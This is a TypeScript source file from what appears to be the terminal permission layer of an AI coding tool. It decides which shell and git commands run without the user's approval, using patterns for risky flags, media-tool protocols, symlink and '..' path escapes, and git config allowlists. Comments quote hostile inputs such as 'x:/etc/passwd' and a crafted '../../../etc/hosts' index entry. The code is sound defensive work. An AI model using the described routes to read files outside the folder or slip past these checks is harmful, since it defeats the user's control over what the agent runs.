    const own = rest.indexOf('--') >= 0 ? rest.slice(0, rest.indexOf('--')) : rest
    if (own.some((v) => /^--[a-z._-]*(shell|script|node|onload|exec|git|editor|config|hook|require|preload|loader|import|registry|cache|init|tsconfig|env-file|bin)[a-z._-]*(=|$|\.)/.test(v) || /^-[erc]$/.test(v))) return true
  }
  // git: a merge strategy names a program (git-merge-<name>) found on the PATH
  if (c === 'git' && rest.some((v, i) => /^(--strategy(=|$)|-s$)/.test(v) && rest[0] === 'pull')) return true
  if (c === 'cargo' && rest.some((v) => /^(--config|-Z)(=|$)/.test(v))) return true
  if (c === 'go' && rest.some((v) => /^-(toolexec|exec|overlay)(=|$)/.test(v))) return true
  // ffmpeg, ffprobe and magick read a `name:` prefix as a protocol or a coder (async:, concat:, subfile:, msl:, label:@,
  // ephemeral:, ...): never one (http too, since the review of 2026-12-02), a pipe (`|cmd`) or a list file (`@list`)
  // ffmpeg and ffprobe list files and playlists name other files to read (`-f concat`, `-safe`, hls, m3u8, .txt lists)
  if ((c === 'ffmpeg' || c === 'ffprobe') && rest.some((v, i) => /^-{1,2}safe$/.test(v) || (/^-{1,2}f$/.test(v) && /^(concat|hls|ffconcat|m3u8?|playlist)/i.test(rest[i + 1] ?? '')) || /\.(m3u8?|txt|ffconcat|pls|xspf)$/i.test(v) || /^(concat|hls)/i.test(v))) return true
  if ((c === 'magick' || c === 'ffmpeg' || c === 'ffprobe') && rest.some((v) => /^\|/.test(v) || v.includes('@') || /^[A-Za-z][A-Za-z0-9+.-]*:/.test(v) || /^-{1,2}(\/|[a-z_]*script|attach|dump_attachment)/i.test(v))) return true
  // review of #918: their filter strings have their own escapes (`movie=\/Users\/me\/x.png` is /Users/me/x.png), so
  // a `\` hides a path from the checks here; an address (`://`) or a protocol name inside a word reads or sends data
  // over the network or from a file (`-vf metadata=file=…`, output to http://…); and some filters and formats load a
  // program from a file (ladspa, lv2, frei0r, vapoursynth, avisynth). All are asked every time.
  if ((c === 'magick' || c === 'ffmpeg' || c === 'ffprobe') && w.slice(1).some((x) => x.raw.includes('\\') || x.value.includes('\\') || x.value.includes('://') || MEDIA_PROTOCOL.test(x.value) || CODE_FILTER.test(x.value) || /\.(avs|vpy)$/i.test(x.value))) return true
  // (and the input devices: the screen, a camera, a microphone are read from outside the folder)
  if ((c === 'ffmpeg' || c === 'ffprobe') && rest.some((v, i) => /^-{1,2}f$/.test(v) && /^(vapoursynth|avisynth|avfoundation|x11grab|gdigrab|dshow|vfwcap|v4l2|video4linux2|alsa|pulse|oss|jack|sndio|openal|kmsgrab|fbdev|lavfi_device|decklink|android_camera)$/i.test(rest[i + 1] ?? ''))) return true
  const inst = INSTALL[c]
  if (inst && w[1] && inst.has(w[1].value)) return true
  // a bare `yarn` installs
  if (c === 'yarn' && w.length === 1) return true
  // python -m pip install, python3 -m pip install
  if (/^python3?$/.test(c) && w[1]?.value === '-m' && w[2]?.value === 'pip') return true
  return false
}

// ------------------------------------------------------------------ paths

/** A path as the shell sees it: `~` is the home folder, a relative one is under `cwd`. */
function absOf(value: string, cwd: string, home: string): string {
  if (value === '~') return home
  if (value.startsWith('~/')) return join(home, value.slice(2))
  return isAbsolute(value) ? resolve(value) : resolve(cwd, value)
}

const within = (p: string, folder: string) => p === folder || p.startsWith(folder.endsWith(sep) ? folder : folder + sep)

/** Is `abs` inside `folder` for certain: no symlink on the way from the folder down (or anywhere, outside it), and its
 * real path (or its deepest existing folder's) inside the folder. A path this cannot resolve is not inside (asked);
 * only a part that does not exist yet (a new output file) is read by the real path of the folder above it. */
export function insideFolder(abs: string, folder: string): boolean {
  if (!within(abs, folder)) return false
  const rel = relative(folder, abs)
  let cur = folder
  let last = folder
  for (const seg of rel ? rel.split(sep) : []) {
    cur = join(cur, seg)
    let st
    try {
      st = lstatSync(cur)
    } catch (e) {
      // not there yet (a new file): the deepest folder that is there must be inside; any other error is asked
      if ((e as NodeJS.ErrnoException)?.code !== 'ENOENT') return false
      try { return within(realpathSync(last), folder) } catch { return false }
    }
    if (st.isSymbolicLink()) return false
    last = cur
  }
  try { return within(realpathSync(abs), folder) } catch { return false }
}

/** something by this name is in `cwd` (a file or link whose name starts with a dash) */
function existsIn(value: string, cwd: string): boolean {
  try { return value.length < 256 && !value.includes('\0') && !!lstatSync(join(cwd, value)) } catch { return false }
}

/** a word that names a path: absolute, from the home folder, with a `..` step, with a slash, or an existing file or
 * folder under the working folder. An address (`https://h/x`) is one too: to a program it is the relative path
 * `https:/h/x` when it opens it as a file, and a symlink named `https:` in the folder would make that a path outside.
 * It is read by its real path, so with no `https:` there it stays in the folder and `curl https://…` is unchanged. */
function pathLike(value: string, cwd: string): boolean {
  if (!value) return false
  if (value.startsWith('/') || value === '~' || value.startsWith('~/')) return true
  if (value.split('/').includes('..') || value === '..') return true
  if (value.includes('/')) return true
  try { return value !== '.' && value.length < 256 && !!lstatSync(join(cwd, value)) } catch { return false }
}

/** Paths written inside a word (security reviews of #918): a short option's value (`-f/tmp/x`, `-f./link/x.mk`),
 * what follows `=`, `:` or `,` (`movie=link/s.png`, `x:/etc/passwd`), a `file:` URL anywhere in the word
 * (`async:file:///Users/…`), and any `~/` or `..` step. Every one is checked by its real path, relative ones too; an
 * address after `=` (`OUT=https://h/x`) is checked whole, as the relative path it is to the shell. */
function embedded(value: string): { paths: string[]; unsure: boolean } {
  const paths: string[] = []
  if (/(^|[\/=:,])\.\.([\/,:]|$)/.test(value) || value.includes('~/') || /[=:,]~/.test(value)) return { paths, unsure: true }
  // a file: URL anywhere names a path on this computer
  for (const m of value.matchAll(/file:(?:\/\/[^/]*)?([^\s,;'"\])}]*)/gi)) {
    if (!m[1]) return { paths, unsure: true }
    paths.push(m[1])
  }
  // -Xvalue (a short option and its value in one word)
  const short = /^-[A-Za-z0-9_]([^=]+)$/.exec(value)
  if (short && /[\/.]/.test(short[1]!)) paths.push(short[1]!)
  // after = : , ( [ and the like
  for (const m of value.matchAll(/[=:,;(\[{'"@]([^\s=:,;'"\])}]+)/g)) {
    const v = m[1]!
    if (v.startsWith('//')) continue
    paths.push(v)
  }
  // an address after = , ( [ and the like (`OUT=https://h/x`), whole: a relative path when opened as a file (pathLike)
  for (const m of value.matchAll(/[=,;(\[{'"@]([^\s=:,;'"\])}]+:\/\/[^\s,;'"\])}]*)/g)) paths.push(m[1]!)
  return { paths, unsure: false }
}

/** every path the part names stays in the folder (its arguments, an option's value after `=`, its redirect targets,
 * the wrappers' own options, and paths written inside a word) */
function pathsInside(n: Normal, p: Part, cwd: string, folder: string, home: string): boolean {
  // after `--` every word is a name, dashes or not (`cat -- -x`)
  let names = false
  for (const w of [...n.wrapperArgs, ...n.words.slice(1)]) {
    if (!names && w.value === '--') { names = true; continue }
    // an unquoted glob with a slash: what it matches is not known here (`lin*/.zshrc` through a symlink)
    if (w.glob && w.value.includes('/')) return false
    const inside = embedded(w.value)
    if (inside.unsure) return false
    // absolute ones, and relative ones that name something there (a symlink on the way is refused by insideFolder)
    for (const a of inside.paths) if ((isAbsolute(a) || pathLike(a, cwd)) && !insideFolder(absOf(a, cwd, home), folder)) return false
    const vals = [w.value]
    const eq = w.value.indexOf('=')
    if (w.value.startsWith('-') && eq > 0) vals.push(w.value.slice(eq + 1))
    for (const v of vals) {
      // a flag, unless it names something here (a file `-x`, or the value of `-f -x`; review of #1001): checked as a path
      if (v.startsWith('-') && v === w.value && !names && !existsIn(v, cwd)) continue
      if (!pathLike(v, cwd)) continue
      // a glob outside the folder (/etc/*): its matches are not known here
      if (!insideFolder(absOf(v, cwd, home), folder)) return false
    }
  }
  for (const r of p.redirects) {
    if (!r.target) continue
    const v = r.target.value
    if (v === '/dev/null') continue
    if (r.target.glob || v === '') return false
    if (embedded(v).unsure) return false
    if (!insideFolder(absOf(v, cwd, home), folder)) return false
  }
  return true
}

// ------------------------------------------------------------------ Claude Code's read-only set

const READ_ONLY = new Set(['ls', 'cat', 'head', 'tail', 'grep', 'wc', 'which', 'diff', 'stat', 'du', 'pwd', 'echo', 'cd'])

/** The flags the read-only commands that walk folders may take with no click (re-audit 2026-12-03 P2-1): a list of what
 * is known to stay on the paths written, never "everything but the bad ones". Following a symlink while walking would
 * read what it points at outside the folder (`grep -R`, `ls -L`, `du -L`), and some greps run programs (`--filter`).
 * Any other flag asks. `short`: single-letter flags (several may share one word, `-rn`); `valued`: letters whose value
 * follows (in the same word or the next); `long`: whole long options. */
const RO_FLAGS: Record<string, { short: string; valued?: string; long: RegExp }> = {
  // not -L, -H (follow links) or anything else
  ls: { short: '1aAbBcCdFghiklmnoprRsStTuUvx', long: /^--(all|almost-all|human-readable|si|classify|reverse|recursive|size|inode|directory|numeric-uid-gid|full-time|group-directories-first|color(=(always|never|auto))?|sort=(name|none|size|time|version|extension|width)|time=(atime|access|use|ctime|status|birth|creation|mtime|modification))$/ },
  // -r follows only the links written on the line (checked like every path); not -R/-S/--dereference-recursive (follow
  // every link), -O/-p/-d/-D (differ between greps, or recurse), --filter (runs programs) or other long options
  grep: { short: 'EFGHIPUZabchilLnoqrsvwxyz', valued: 'ABCefm', long: /^--(recursive|ignore-case|no-ignore-case|invert-match|word-regexp|line-regexp|count|files-with-matches|files-without-match|line-number|no-filename|with-filename|only-matching|quiet|silent|no-messages|extended-regexp|fixed-strings|basic-regexp|perl-regexp|text|null|byte-offset|(color|colour)(=(always|never|auto))?|(include|exclude|exclude-dir)=[^/]*|(max-count|context|after-context|before-context)=\d+|binary-files=(binary|text|without-match)|regexp=.*)$/ },
  // not -L, -H (follow links)
  du: { short: 'abcghkmsx', valued: 'd', long: /^--(all|bytes|total|human-readable|si|summarize|one-file-system|apparent-size|max-depth=\d+)$/ },
  // not --files0-from (the names come from a file; review of #1001)
  wc: { short: 'clmwL', long: /^--(bytes|chars|lines|words|max-line-length)$/ },
  // two files only (diffOperands): not -r (walks folders, following links)
  diff: { short: 'abBdEiNpqstTuwy', valued: 'UC', long: /^--(unified(=\d+)?|context(=\d+)?|brief|report-identical-files|ignore-case|ignore-all-space|ignore-space-change|ignore-blank-lines|ignore-tab-expansion|text|side-by-side|(color)(=(always|never|auto))?|minimal|expand-tabs|strip-trailing-cr|normal)$/ },
}

/** the flags of a command in RO_FLAGS are all on its list (true for the other commands) */
function roFlagsOk(cmd: string, words: Word[]): boolean {
  const f = RO_FLAGS[cmd]
  if (!f) return true
  for (const w of words) {
    const v = w.value
    if (v === '--') break
    if (!v.startsWith('-') || v === '-') continue
    if (v.startsWith('--')) { if (!f.long.test(v)) return false; continue }
    for (let i = 1; i < v.length; i++) {
      const ch = v[i]!
      if (f.valued?.includes(ch)) break
      if (/\d/.test(ch) && (cmd === 'grep' || cmd === 'diff')) continue
      if (!f.short.includes(ch)) return false
    }
  }
  return true
}

/** diff with no click: files only, never a folder (diff of two folders reads the files in them, through links too) */
function diffOperandsOk(words: Word[], cwd: string): boolean {
  let flags = true
  for (const w of words) {
    if (flags && w.value === '--') { flags = false; continue }
    if (flags && w.value.startsWith('-') && w.value !== '-') continue
    if (w.value === '-') continue
    try { if (statSync(resolve(cwd, w.value)).isDirectory()) return false } catch { /* not there: diff says so */ }
  }
  return true
}

/** the home folder, or a folder above it (`/Users`, `/`): the read-only set and rules of such a folder would reach the
 * whole home folder (re-audit 2026-12-03 P3-2) */
export const homeOrAbove = (folder: string, home: string) => within(home, folder)
const GIT_READS = new Set(['status', 'log', 'diff', 'show', 'branch', 'rev-parse'])
const GIT_BRANCH_WRITES = /^(-[dDmMcCfu]|--delete|--move|--copy|--force|--set-upstream.*|--unset-upstream|--edit-description|--track|--no-track)$/

/** The keys a repository's own config (local or worktree scope) may hold for a git read to run with no click: an
 * ALLOWLIST (review of #1035: a blocklist missed `[diff "x=y"] textconv` and `diff.orderFile`). Each is a setting git
 * itself reads as a plain value, never a program, a driver or another file. `section.leaf` or `section.*.leaf` (any
 * subsection), lower case as git prints them. Anything else: asked. core.hooksPath is here because hooks are off for
 * these runs (gitSeal); husky sets it. */
const GIT_SAFE_KEYS = new Set([
  'core.repositoryformatversion', 'core.filemode', 'core.bare', 'core.logallrefupdates', 'core.ignorecase', 'core.precomposeunicode',
  'core.symlinks', 'core.autocrlf', 'core.eol', 'core.safecrlf', 'core.checkstat', 'core.trustctime', 'core.quotepath', 'core.hookspath',
  'core.sparsecheckout', 'core.sparsecheckoutcone', 'core.untrackedcache', 'core.commitgraph', 'core.multipackindex', 'core.compression',
  'remote.*.url', 'remote.*.pushurl', 'remote.*.fetch', 'remote.*.tagopt', 'remote.*.prune',
  'branch.*.remote', 'branch.*.merge', 'branch.*.rebase', 'branch.*.pushremote', 'branch.*.description', 'branch.*.vscode-merge-base',
  // (not extensions.refStorage: reftable's tables.list names files git opens; third review of #1035)
  'user.name', 'user.email', 'init.defaultbranch', 'extensions.objectformat', 'extensions.worktreeconfig',
  'pull.rebase', 'pull.ff', 'push.default', 'push.autosetupremote', 'fetch.prune', 'gc.auto', 'diff.algorithm', 'diff.renames', 'diff.indentheuristic',
  // what GitHub's CLI, signing setups and git-lfs leave (values only: no gpg.*.program, no lfs transfer agents; the
  // signature itself is never checked on these runs)
  'remote.*.gh-resolved', 'commit.gpgsign', 'tag.gpgsign', 'user.signingkey', 'gpg.format',
  'lfs.repositoryformatversion', 'lfs.url', 'lfs.pushurl', 'lfs.locksverify', 'lfs.*.access', 'lfs.*.locksverify',
  // plain settings of maintenance, merge and rebase defaults, Windows' git and the index (none names a program or a file)
  'maintenance.auto', 'maintenance.strategy', 'rerere.enabled', 'merge.conflictstyle', 'rebase.autostash', 'core.longpaths', 'core.fscache',
  'index.version', 'feature.manyfiles', 'status.showuntrackedfiles', 'fetch.writecommitgraph',
  'diff.colormoved', 'rerere.autoupdate',
])
/** whole sections of plain values: colours */
const GIT_SAFE_SECTIONS = new Set(['color'])

/** a key as git prints it (`section.leaf`, `section.<subsection, anything>.leaf`) is on GIT_SAFE_KEYS */
function gitKeySafe(key: string): boolean {
  const first = key.indexOf('.')
  const last = key.lastIndexOf('.')
  if (first <= 0 || last === key.length - 1) return false
  const section = key.slice(0, first).toLowerCase()
  if (GIT_SAFE_SECTIONS.has(section)) return true
  const leaf = key.slice(last + 1).toLowerCase()
  return GIT_SAFE_KEYS.has(first === last ? `${section}.${leaf}` : `${section}.*.${leaf}`)
}

/** The keys of git's own `--list -z` output (`key\nvalue\0`, or `key\0` for a bare key): git's parser, so a `=`, a
 * quote or a bracket in a subsection name, several sections on one line or CRLF read as git reads them. */
function gitConfigKeys(out: string): string[] {
  return out.split('\0').filter((r) => r !== '').map((r) => { const nl = r.indexOf('\n'); return nl < 0 ? r : r.slice(0, nl) })
}

/** The command-line config of a git read that runs with no click (main/terminal.ts aiTabEnv, and the check below): no
 * hook, no fsmonitor, no pager or external diff, no signature check, no walk into a submodule, no transport at all (no
 * fetch of missing objects, no credential helper). Filters cannot be turned off this way (their driver names are the
 * repository's), and a `.gitmodules` `ignore = none` wins over diff.ignoreSubmodules: gitRunsPrograms is the gate,
 * this is the second line. */
export function gitSeal(platform: NodeJS.Platform = process.platform): (readonly [string, string])[] {
  return [
    ['core.hooksPath', platform === 'win32' ? 'NUL' : '/dev/null'],
    ['log.showSignature', 'false'],
    ['diff.ignoreSubmodules', 'all'],
    ['status.submoduleSummary', 'false'],
    ['submodule.recurse', 'false'],
    ['protocol.allow', 'never'],
    ['credential.helper', ''],
    // files whose content names other files git then opens: the multi-pack-index (PNAM) and the commit-graph chain are
    // not read at all (third review of #1035); reftable is refused by the allowlist
    ['core.multiPackIndex', 'false'],
    ['core.commitGraph', 'false'],
  ]
}

/** The environment of a sealed git run, under the command-line config (gitSeal): none of the person's GIT_* variables
 * (GIT_DIR, GIT_OBJECT_DIRECTORY, GIT_EXTERNAL_DIFF, GIT_CONFIG_*, ... would make the run read another repository than
 * the check did), no system or global config (review of #1035: the person's global `filter.lfs.process` ran on a
 * no-click `git status` for a `.gitattributes` of the folder; only the repository's own config applies, and the
 * allowlist covers it), a PATH of absolute folders only, and on Windows no program looked up in the current folder. */
export function gitSealedBase(env: Readonly<Record<string, string | undefined>>, platform: NodeJS.Platform = process.platform): Record<string, string> {
  const out: Record<string, string> = {}
  for (const [k, v] of Object.entries(env)) if (typeof v === 'string' && !/^GIT_/i.test(k)) out[k] = v
  const pathKey = Object.keys(out).find((k) => k.toUpperCase() === 'PATH')
  if (pathKey) {
    const delim = platform === 'win32' ? ';' : ':'
    out[pathKey] = out[pathKey]!.split(delim).filter((d) => absDir(d, platform)).join(delim)
  }
  out.GIT_CONFIG_NOSYSTEM = '1'
  out.GIT_CONFIG_GLOBAL = platform === 'win32' ? 'NUL' : '/dev/null'
  if (platform === 'win32') out.NoDefaultCurrentDirectoryInExePath = '1'
  return out
}

/** a PATH entry that is an absolute local folder (not relative, not empty, not a share) */
function absDir(d: string, platform: NodeJS.Platform): boolean {
  if (!d || /^[\\/]{2}/.test(d)) return false
  return platform === 'win32' ? /^[A-Za-z]:[\\/]/.test(d) : d.startsWith('/')
}

/** git's own program, by an absolute path from PATH: never one in the folder (review of #1035: on Windows a spawn
 * with `cwd` looks for git.exe in that folder before PATH, so a git.exe the repository ships would run in the check) */
export function gitProgram(folder: string, env: Readonly<Record<string, string | undefined>> = process.env, platform: NodeJS.Platform = process.platform): string | null {
  const pathKey = Object.keys(env).find((k) => k.toUpperCase() === 'PATH')
  const value = pathKey ? env[pathKey] ?? '' : ''
  for (const dir of value.split(platform === 'win32' ? ';' : ':')) {
    if (!absDir(dir, platform) || within(resolve(dir), folder)) continue
    const file = join(dir, platform === 'win32' ? 'git.exe' : 'git')
    try { if (statSync(file).isFile()) return file } catch { /* not here */ }
  }
  return null
}

/** A path git keeps in its index passes git's verify_path (review of #1035: a crafted entry `../../../etc/hosts` made
 * `git diff` print any file): relative, no empty, `.` or `..` part, no `.git` part in any case or NTFS/HFS spelling
 * (`.GIT.`, `git~1`, ignorable characters), no backslash, and on Windows no colon (a stream or a drive). */
export function gitIndexPathOk(p: string): boolean {
  if (!p || p.startsWith('/') || /[\\\u0000]/.test(p) || (process.platform === 'win32' && p.includes(':'))) return false
  for (const seg of p.split('/')) {
    if (seg === '' || seg === '.' || seg === '..') return false
    const bare = seg.toLowerCase().replace(/[\u200b-\u200f\u202a-\u202e\u206a-\u206f\ufeff]/g, '').replace(/[. ]+$/, '')
    if (bare === '.git' || bare === 'git~1' || bare === '.gitmodules' && seg !== '.gitmodules') return false
  }
  return true
}

/** A path as written in a git file (`.git`'s `gitdir:`, `commondir`, an alternates line): false when it names another
 * computer or device (`\\host\share`, `\\?\`, `\\.\`, `//host`), a drive's current folder (`C:rel`), is C-quoted, has a
 * control character or space at an end. Checked as text, before any file system call touches it. */
function gitPathText(t: string): boolean {
  if (!t || t.length > 4096 || /[\u0000-\u001f\u007f]/.test(t) || t.trim() !== t) return false
  if (/^[\\/]{2}/.test(t) || /^[A-Za-z]:(?![\\/])/.test(t) || t.startsWith('"')) return false
  return true
}

/** `text` (a path from a git file) against `base`: its absolute path when it is inside `folder` for certain (no link on
 * the way, insideFolder) and there; else null */
function gitPathInside(text: string, base: string, folder: string): string | null {
  if (!gitPathText(text)) return null
  const abs = isAbsolute(text) ? resolve(text) : resolve(base, text)
  if (!insideFolder(abs, folder)) return null
  try { lstatSync(abs) } catch { return null }
  return abs
}

/** a small regular file's text (never through a link); undefined: not there; null: there but not readable as one */
function gitFileText(p: string, max = 1_000_000): string | null | undefined {
  let st
  try { st = lstatSync(p) } catch (e) { return (e as NodeJS.ErrnoException)?.code === 'ENOENT' ? undefined : null }
  if (!st.isFile() || st.size > max) return null
  try { return readFileSync(p, 'utf8') } catch { return null }
}

/** an object store and every store its alternates name (git follows them 5 deep) are inside the folder; an
 * http-alternates file with any line is not */
function objectStoresInside(objects: string, folder: string, budget: { left: number }, depth = 0): boolean {
  if (depth > 5 || !insideFolder(objects, folder)) return false
  // every store, walked: no link in its pack/, info/ or loose folders (review of #1035)
  if (depth > 0 && !noLinksUnder(objects, budget)) return false
  for (const name of ['alternates', 'http-alternates']) {
    const text = gitFileText(join(objects, 'info', name))
    if (text === undefined) continue
    if (text === null) return false
    for (const line of text.split('\n')) {
      if (line === '' || line.startsWith('#')) continue
      if (name === 'http-alternates') return false
      const alt = gitPathInside(line, objects, folder)
      if (!alt || !objectStoresInside(alt, folder, budget, depth + 1)) return false
    }
  }
  return true
}

/** The whole git dir and common dir are walked (lstat only) before git reads them: any link, or anything but a file or
 * a folder, at any depth asks (review of #1035: refs/remotes, objects/pack, BISECT_LOG, rebase-merge/*,
 * sharedindex.*, lfs/ as links to another repository were read or written). More than GIT_WALK_MAX entries: asked
 * (a packed repository holds a few hundred; gc packs loose objects at ~6700; a repository with many loose objects or
 * a large lfs/ cache asks until it is packed). */
export const GIT_WALK_MAX = 100_000

/** no link anywhere under `dir` (lstat only); false also when it holds more than `budget.left` entries */
function noLinksUnder(dir: string, budget: { left: number }, skip: readonly string[] = []): boolean {
  let names: string[]
  try { names = readdirSync(dir) } catch (e) { return (e as NodeJS.ErrnoException)?.code === 'ENOENT' }
  for (const name of names) {
    if (skip.includes(name)) continue
    if (--budget.left < 0) return false
    const p = join(dir, name)
    let st
    try { st = lstatSync(p) } catch { return false }
    if (st.isSymbolicLink()) return false
    if (st.isDirectory() && !noLinksUnder(p, budget)) return false
    if (!st.isDirectory() && !st.isFile()) return false
  }
  return true
}

/** the keys of one config file as git parses it, includes NOT followed; null: git could not read it. Run outside any
 * repository (an empty folder of its own, discovery stopped above it), so nothing else is read. */
function gitConfigFileKeys(program: string, file: string, env: Record<string, string>): string[] | null {
  let tmp = ''
  try {
    tmp = realpathSync(mkdtempSync(join(tmpdir(), 'mycel-gitcfg-')))
    const r = spawnSync(program, ['config', '--file', file, '--no-includes', '--list', '-z'], { cwd: tmp, env: { ...env, GIT_CEILING_DIRECTORIES: dirname(tmp) }, encoding: 'utf8', timeout: 5000, stdio: ['ignore', 'pipe', 'ignore'], maxBuffer: 4 * 1024 * 1024 })
    return r.error || r.status !== 0 ? null : gitConfigKeys(r.stdout)
  } catch { return null } finally { if (tmp) try { rmdirSync(tmp) } catch { /* left empty in the temp folder */ } }
}

/** `cwd` is a folder under `folder` (by real path) and no `.git` or bare-looking repository is in it or between it and
 * `folder`: git run there uses the folder's repository */
function subfolderOfRepo(cwd: string, folder: string): boolean {
  let real: string
  try { real = realpathSync(cwd) } catch { return false }
  if (real === folder) return true
  if (!within(real, folder) || !insideFolder(real, folder)) return false
  for (let d = real; d !== folder; d = dirname(d)) {
    if (exists(join(d, '.git')) || bareLike(d)) return false
    if (dirname(d) === d) return false
  }
  return true
}

/** looks like a bare repository (git takes such a folder as its git dir) */
const bareLike = (d: string) => { try { lstatSync(join(d, 'HEAD')) } catch { return false } return [join(d, 'objects'), join(d, 'commondir')].some((p) => { try { lstatSync(p); return true } catch { return false } }) }
const exists = (p: string) => { try { lstatSync(p); return true } catch { return false } }

/** Can a git read run sealed in `folder` (re-audits 12-03 P2-7 and 12-03b P2-A, P2-B: docs/decisions/20261203-terminal-git-sealed-reads.md)?
 * True ("runs programs or reaches out"): asked. False: one repository whose work tree is this folder, whose git dir,
 * common dir and object stores are all inside it, whose own config holds only allowlisted plain settings
 * (GIT_SAFE_KEYS), and that has no other repository git status would walk into; or no repository at all.
 * 1. Before git reads the repository, read where git would read from: `.git` (a folder, or a file `gitdir: …`),
 *    `commondir`, the alternates (also of the alternates). Each path is checked as text (no share, no `\\?\`, no
 *    `C:rel`) and then by insideFolder (no link on the way, real path inside). No link at any depth in the git dir's
 *    refs, objects, logs, worktrees, info (bounded walk). The config files are parsed by git alone (`--file`,
 *    `--no-includes`, outside any repository): an include or any key off the allowlist is asked. A `.git` or a
 *    bare-looking repository in a folder above: asked (git status would read that one).
 * 2. Then git, with the sealed config (gitSeal) and none of the person's GIT_* variables: the work tree, git dir and
 *    common dir it reports must be inside; local and worktree config on the allowlist again; no checked-out gitlink
 *    (a submodule or an embedded repository, whose own config git status uses: its filters run) and no initialised
 *    submodule; no untracked repository but this one's own worktrees. Git cannot answer: asked. */
export function gitRunsPrograms(folder: string): boolean {
  // 1. where the repository is, read here
  const dotGit = join(folder, '.git')
  let gitDir: string
  let st
  try { st = lstatSync(dotGit) } catch (e) {
    if ((e as NodeJS.ErrnoException)?.code !== 'ENOENT') return true
    // no `.git` here: git would look in the folders above (or take the folder as a bare repository)
    for (let d = folder; ; d = dirname(d)) {
      if (bareLike(d) || (d !== folder && exists(join(d, '.git')))) return true
      if (dirname(d) === d) return false
    }
  }
  if (st.isDirectory()) gitDir = dotGit
  else if (st.isFile()) {
    const text = gitFileText(dotGit, 4096)
    // trimmed as git trims it (only line ends): `gitdir: g ` names `g `, which gitPathText refuses
    const m = typeof text === 'string' ? /^gitdir: ([^\n]*)$/.exec(text.replace(/[\r\n]+$/, '')) : null
    const at = m ? gitPathInside(m[1]!, folder, folder) : null
    if (!at) return true
    gitDir = at
  } else return true
  let common = gitDir
  const cd = gitFileText(join(gitDir, 'commondir'), 4096)
  if (cd === null) return true
  if (cd !== undefined) {
    const at = gitPathInside(cd.replace(/[\r\n]+$/, ''), gitDir, folder)
    if (!at) return true
    common = at
  }
  const program = gitProgram(folder)
  if (!program) return true
  const env = gitSealedBase(process.env)
  env.GIT_OPTIONAL_LOCKS = '0'
  env.GIT_TERMINAL_PROMPT = '0'
  const seal: (readonly [string, string])[] = [['core.fsmonitor', 'false'], ['core.pager', 'cat'], ...gitSeal()]
  seal.forEach(([k, v], i) => { env[`GIT_CONFIG_KEY_${i}`] = k; env[`GIT_CONFIG_VALUE_${i}`] = v })
  env.GIT_CONFIG_COUNT = String(seal.length)
  const budget = { left: GIT_WALK_MAX }
  for (const dir of new Set([gitDir, common])) {
    // (hooks/ is never read: hooks are off for these runs, core.hooksPath in gitSeal)
    if (!insideFolder(dir, folder) || !noLinksUnder(dir, budget, ['hooks'])) return true
    // the config, read by git's own parser with includes off, before git reads it as a repository: an include of any
    // kind, or any key not on the allowlist, is asked (so the check itself never opens a file the config names)
    for (const f of ['config', 'config.worktree']) {
      const text = gitFileText(join(dir, f))
      if (text === null) return true
      if (text === undefined) continue
      const keys = gitConfigFileKeys(program, join(dir, f), env)
      if (!keys || !keys.every(gitKeySafe)) return true
    }
  }
  if (!objectStoresInside(join(common, 'objects'), folder, budget)) return true
  try { if (readdirSync(join(common, 'modules')).length) return true } catch { /* no submodules */ }

  // 2. git itself, sealed
  const git = (args: string[]) => {
    try {
      const r = spawnSync(program, args, { cwd: folder, env, encoding: 'utf8', timeout: 5000, stdio: ['ignore', 'pipe', 'ignore'], maxBuffer: 64 * 1024 * 1024 })
      return r.error || r.status !== 0 ? null : r.stdout
    } catch { return null }
  }
  const where = git(['rev-parse', '--is-inside-work-tree', '--show-toplevel', '--absolute-git-dir', '--git-common-dir'])
  if (where === null) return true
  const [inside, top, absGit, commonOut] = where.split(/\r?\n/)
  if (inside !== 'true' || !top || !absGit || !commonOut) return true
  const real = (p: string) => { try { return realpathSync(p) } catch { return null } }
  const realTop = real(top)
  if (!realTop || !within(realTop, folder)) return true
  // the git dir and common dir git itself uses are the ones checked above (not only "inside")
  if (real(absGit) !== real(gitDir) || real(resolve(folder, commonOut)) !== real(common)) return true
  // the repository's config as git sees it now (local and worktree scope): the allowlist again
  const list = git(['config', '--list', '-z', '--show-scope', '--no-includes'])
  if (list === null) return true
  for (const rec of list.split('\0')) {
    const tab = rec.indexOf('\t')
    const scope = rec.slice(0, tab)
    if ((scope === 'local' || scope === 'worktree') && !gitKeySafe(gitConfigKeys(rec.slice(tab + 1))[0] ?? '')) return true
  }
  // a gitlink with a repository in its folder: git status runs in it, with its own config (its filters)
  const staged = git(['ls-files', '--stage', '-z'])
  if (staged === null) return true
  for (const rec of staged.split('\0')) {
    if (rec === '') continue
    const path = rec.slice(rec.indexOf('\t') + 1)
    // every path in the index as git itself would accept it (a crafted `../x` reads a file outside)
    if (!gitIndexPathOk(path)) return true
    if (rec.startsWith('160000 ') && exists(join(folder, path, '.git'))) return true
  }
  // an untracked repository in the folder (not one of this repository's own worktrees); git lists one as `dir/`
  const others = git(['ls-files', '--others', '--exclude-standard', '-z'])
  if (others === null) return true
  for (const rel of others.split('\0')) {
    if (!rel.endsWith('/')) continue
    const nested = join(folder, rel, '.git')
    let ns
    try { ns = lstatSync(nested) } catch { continue }
    if (!ns.isFile()) return true
    const text = gitFileText(nested, 4096)
    const m = typeof text === 'string' ? /^gitdir: ([^\n]*)$/.exec(text.replace(/[\r\n]+$/, '')) : null
    const at = m ? gitPathInside(m[1]!, join(folder, rel), folder) : null
    if (!at || !within(at, join(common, 'worktrees'))) return true
  }
  return false
}

/** git takes any unique start of a long option (`--ext-dif`, `--textco`, `--show-sig`, `--sor=x`): one that starts a
 * refused option is refused too, for the reads in the folder and anywhere (final security review of #1345) */
const REFUSED_LONG = ['--output', '--ext-diff', '--textconv', '--exec-path', '--no-index', '--open-files-in-pager', '--show-signature', '--sort', '--format', '--set-upstream-to', '--unset-upstream', '--edit-description', '--delete', '--move', '--copy', '--force', '--track', '--no-track', '--create-reflog', '--recurse-submodules', '--ignore-submodules', '--upload-pack', '--receive-pack']
function gitLongRefused(sub: string, args: readonly string[]): boolean {
  for (const v of args) {
    if (!v.startsWith('--') || v === '--') continue
    const name = v.split('=')[0]!
    if (name.length >= 4 && REFUSED_LONG.some((r) => r.startsWith(name) && (sub === 'branch' || sub === 'tag' || !['--sort', '--format'].includes(r)))) return true
  }
  return false
}

/** `git status`, `log`, `diff`, `show`, `branch` (no name) or `rev-parse` with no output file, in a repository whose own
 * config starts no program (`words[0]` is git). Also the PowerShell reader's git reads (terminal-rules-ps.ts). */
